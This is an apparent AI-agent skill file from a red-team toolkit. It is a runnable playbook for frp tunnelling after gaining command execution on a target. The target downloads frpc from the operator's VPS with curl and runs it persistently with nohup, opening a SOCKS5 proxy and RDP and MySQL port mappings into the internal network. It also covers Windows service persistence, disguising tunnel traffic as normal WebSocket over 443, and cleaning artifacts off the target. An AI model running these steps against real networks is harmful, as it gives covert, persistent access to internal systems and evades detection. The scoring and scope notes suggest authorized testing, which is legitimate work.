---
name: frp-tunnel
description: "frp intranet penetration: run frps on your own VPS and frpc on the target to obtain a stable socks5 and port mappings"
whenToUse: "Command execution/RCE is available and the target has egress; a long-lived stable tunnel is needed, or an intranet port must be mapped so the operator can access it directly"
role: internal
enabled: true
---

# frp (intranet penetration, the most stable long-lived tunnel)

> **Load the VPS configuration first**: every `$REDTEAM_VPS_HOST` / `$VPS_USER` in this skill comes from the local configuration,
> written into `$DSH_HOME/.env` on first use by `bash $DSH_HOME/redteam/setup.sh`. Source it once before each command:
> ```bash
> set -a; . "$DSH_HOME/.env" 2>/dev/null || . "$HOME/.dsh/.env"; set +a
> VPS_USER="${REDTEAM_VPS_USER:-ubuntu}"; VPS="$REDTEAM_VPS_HOST"
> ```
> If it was never configured, run `setup.sh` once (skill `redteam-setup`); it also verifies SSH connectivity and the payload service.

`frp` is the **most stable and most commonly used** penetration solution: run `frps` (server) on the VPS and `frpc` (client) on the target
to map out intranet socks5 or any port. Compared with suo5/chisel it is **designed for long-term stable operation** (auto-reconnect, multiplexing, TLS),
so it fits the intranet channel you want to **keep up long term** after breaking in.

**Division of labour**: with a WebShell -> `suo5-tunnel`; with only command execution and a fast intranet entry -> `chisel-tunnel`;
for **long-term stability plus handing a port to the operator** -> this skill.

## Local binaries

| File | Path | Purpose |
| --- | --- | --- |
| frps | `$DSH_HOME/redteam/toolkit/frp/frps` | Server on the VPS |
| frpc | `$DSH_HOME/redteam/toolkit/frp/frpc` | Client on the target |

Already synced to the VPS payload directory `http://$REDTEAM_VPS_HOST:9100/`. The VPS also holds a sample `frps` configuration.

## 1. VPS side: start frps (do this first)

```bash
# 1) Upload and prepare (local -> VPS)
scp -i $DSH_HOME/redteam/toolkit/vps/id_rsa \
    $DSH_HOME/redteam/toolkit/frp/frps $VPS_USER@$REDTEAM_VPS_HOST:/root/frps

# 2) Write the configuration (on the VPS)
cat > /root/frps.toml <<'EOF'
bindPort = 7000                 # frpc connection port
auth.method = "token"
auth.token = "<RANDOM_STRONG_TOKEN>"   # required: anything public must have a token, otherwise scanners freeload

# Optional: vhostHTTPPort / vhostHTTPSPort for HTTP-type penetration
EOF

# 3) Run it inside tmux (must survive SSH disconnects)
tmux new -s frps
/root/frps -c /root/frps.toml
```

**Open the VPS security group**: `7000` (the frpc connection port) plus the ports you map out afterwards (e.g. `1080`, `13389`).

## 2. Target side: run frpc

```bash
# 1) Pull the binary (through the existing command execution point)
curl -s http://$REDTEAM_VPS_HOST:9100/frpc -o /tmp/frpc && chmod +x /tmp/frpc

# 2) Write the configuration
cat > /tmp/frpc.toml <<'EOF'
serverAddr = "$REDTEAM_VPS_HOST"
serverPort = 7000
auth.method = "token"
auth.token = "<SAME_TOKEN_AS_FRPS>"

# (1) Intranet SOCKS5 (most useful: the whole intranet becomes reachable)
[[proxies]]
name = "socks5"
type = "tcp"
remotePort = 1080
[proxies.plugin]
type = "socks5"

# (2) Specific port mapping (e.g. intranet RDP -> VPS 13389)
# [[proxies]]
# name = "rdp"
# type = "tcp"
# localIP = "10.0.0.5"
# localPort = 3389
# remotePort = 13389

# (3) Optional: HTTP type (pair with frps vhostHTTPPort when only 80/443 egress is allowed)
# [[proxies]]
# name = "web"
# type = "tcp"
# localIP = "10.0.0.6"
# localPort = 8080
# remotePort = 18080
EOF

# 3) Run it persistently in the background (nohup + auto-reconnect)
nohup /tmp/frpc -c /tmp/frpc.toml > /tmp/frpc.log 2>&1 &
# Windows target: frpc.exe -c C:\Windows\Temp\frpc.toml (persist via sc create as a service if needed)
```

## 3. Using the tunnel from this machine

```bash
# SOCKS5 mode: VPS:1080 is the intranet entry
proxychains4 -f runs/proxychains-1080.conf curl -s http://10.0.0.5/
# The config contains: socks5 $REDTEAM_VPS_HOST 1080
# NEVER edit /etc/proxychains4.conf; use -f to point at a temporary config under runs/

# Port mapping mode: connect straight to the VPS port
rdesktop $REDTEAM_VPS_HOST:13389
mysql -h $REDTEAM_VPS_HOST -P 13306 -u root -p
```

## 4. Variants when egress is restricted

| Restriction | Handling |
| --- | --- |
| Only 80/443 egress | frps `bindPort = 443` (or run HTTP type over 80 first); change the frpc port accordingly |
| A TLS middlebox intercepts | frp has `transport.tls.enable = true` (on by default); if needed use `transport.protocol = "kcp"` or `websocket` |
| The target has no egress | frp is unusable -> use the WebShell-side tunnel (`suo5-tunnel`) |
| Traffic must look normal | `transport.protocol = "websocket"` + `transport.tls.enable = true` (looks like an ordinary WebSocket over 443) |

## 5. Persistence and discipline

1. **Must run under tmux (server) / nohup (client)**, otherwise the tunnel dies as soon as the session drops.
2. **The server must set `auth.token`**: port 7000 on a public VPS is scanned by the whole internet, and no token means handing the intranet away.
3. **Do not reuse tokens**: generate a new random token per engagement; shut down promptly with `pkill frps` / `pkill frpc`.
4. **Mind the artifacts on the target**: keep binaries and configuration in `/tmp` and clean up afterwards; on Windows use the `Temp` directory.
5. Start working directly from the targets the operator provides; when the operator adds scope (a C-segment, a domain), execute exactly that.

## 6. Output and persistence (mandatory)

1. **Register the tunnel with `redteam_tunnel_add`**, all fields filled:
   - `kind`: `frp`;
   - `listen`: the address the operator actually uses (e.g. `$REDTEAM_VPS_HOST:1080`);
   - `entry`: the target-side entry (e.g. `/tmp/frpc on 10.0.0.6 -> VPS:7000`);
   - `reach`: **measured reachable netblocks**;
   - `entry_kind`: **`target-outbound`** (the target connects out to our frps - the typical frp shape);
     NEVER register `self-only` for a proxy that only runs on your own VPS -> it will be marked as not a breakout;
   - `command`: the complete frps and frpc commands plus the configuration essentials (token sanitized).
2. **Verify connectivity**: `curl --socks5-hostname $REDTEAM_VPS_HOST:1080 http://<intranet target>/`; only then register it as active;
   then re-check with `redteam_session_check`.
3. **Scoring**: `boundary` (the tunnel reaches the intranet; evidence states "tunnel address | reachable segments | intranet targets actually reached");
   moving laterally through it -> `server-host`.
4. **Deliver to the operator**: provide a directly pasteable `socks5://$REDTEAM_VPS_HOST:1080` or the mapped port, with address and port stated.
5. `redteam_chain_add` for each key action (`stage_code=boundary-logical`); `tool` holds the literal command, `result` the output summary
   (e.g. `frpc registered, proxy socks5 start success`).
